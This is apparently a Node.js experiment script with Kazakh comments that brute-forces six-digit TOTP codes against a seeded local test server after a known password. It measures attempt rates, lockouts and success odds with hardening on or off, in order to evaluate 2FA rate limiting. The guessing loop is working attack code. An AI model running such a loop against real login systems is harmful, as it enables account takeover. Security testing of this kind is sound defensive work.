// E2. TOTP кодын онлайн іріктеу (шабуылдаушы құпиясөзді біледі). ATT&CK: T1110.001 (Password Guessing)
const { performance } = require('node:perf_hooks');
const { REAL, jar, request, csrfOf, passwordStep, testApi } = require('../lib/http');
const { mulberry32, SEED } = require('../lib/prng');
const { SERIES, hardeningMode, save, reset, groupSummary } = require('./common');

const MAX_ATTEMPTS = Number(process.env.MAX_ATTEMPTS || 1000);
const PW = 'Passw0rd!stand';
const P_ONE = 3 / 1e6; // ±1 қадам терезесінде 3 жарамды код бар

// k әрекеттен кейінгі сәттілік ықтималдығы (теория)
const pSuccess = (k) => 1 - (1 - P_ONE) ** k;
// 50% ықтималдыққа жету үшін қажет әрекет саны
const K50 = Math.log(0.5) / Math.log(1 - P_ONE);

async function main() {
  const mode = await hardeningMode();
  const rand = mulberry32(SEED);
  const rows = [];
  const per = { bruteforce: { attempts: [], attempts_per_s: [], locked: [], success: [] } };
  for (let s = 1; s <= SERIES; s++) {
    await reset();
    await testApi('POST', '/seed', { users: [{ username: `e2user${s}`, password: PW, totp: true }] });
    const j = jar();
    const step1 = await passwordStep(j, REAL, `e2user${s}`, PW);
    if (step1.location !== '/login/2fa') throw new Error('құпиясөз қадамы өтпеді');
    let csrf = csrfOf((await request(j, 'GET', `${REAL}/login/2fa`)).text);
    let attempts = 0, locked = false, success = false;
    const t0 = performance.now();
    while (attempts < MAX_ATTEMPTS) {
      const code = String(Math.floor(rand() * 1e6)).padStart(6, '0');
      const r = await request(j, 'POST', `${REAL}/login/totp`, { form: { code, _csrf: csrf } });
      attempts++;
      if (r.status === 302 && r.location === '/home') { success = true; break; }
      if (r.status === 423) { locked = true; break; }
      if (r.status === 302 && r.location === '/login') throw new Error('pending сессия ескірді');
      csrf = csrfOf(r.text) || csrf;
    }
    const secs = (performance.now() - t0) / 1000;
    const rate = attempts / secs;
    per.bruteforce.attempts.push(attempts);
    per.bruteforce.attempts_per_s.push(rate);
    per.bruteforce.locked.push(locked ? 1 : 0);
    per.bruteforce.success.push(success ? 1 : 0);
    rows.push({ series: s, attempts, seconds: secs.toFixed(2), attempts_per_s: rate.toFixed(1), locked, success, p_success_theory: pSuccess(attempts).toExponential(3) });
    console.log(`s${s}: attempts=${attempts} locked=${locked} success=${success} rate=${rate.toFixed(1)}/s`);
  }
  const meanRate = per.bruteforce.attempts_per_s.reduce((a, b) => a + b, 0) / SERIES;
  // HARDENING=on: 5 әрекет / 15 мин = 20 әрекет/сағ; off: өлшенген жылдамдық
  const ratePerHour = mode === 'on' ? (5 / 15) * 60 : meanRate * 3600;
  await save(mode, 'e2-totp-bruteforce', rows, {
    max_attempts: MAX_ATTEMPTS,
    groups: groupSummary(per),
    analytic: {
      p_single: P_ONE,
      attempts_for_50pct: Math.round(K50),
      effective_attempts_per_hour: Math.round(ratePerHour * 10) / 10,
      hours_to_50pct: Math.round((K50 / ratePerHour) * 10) / 10,
      p_success_after_24h: pSuccess(ratePerHour * 24),
    },
  });
}

main().catch((e) => {
  console.error(e);
  process.exit(1);
});
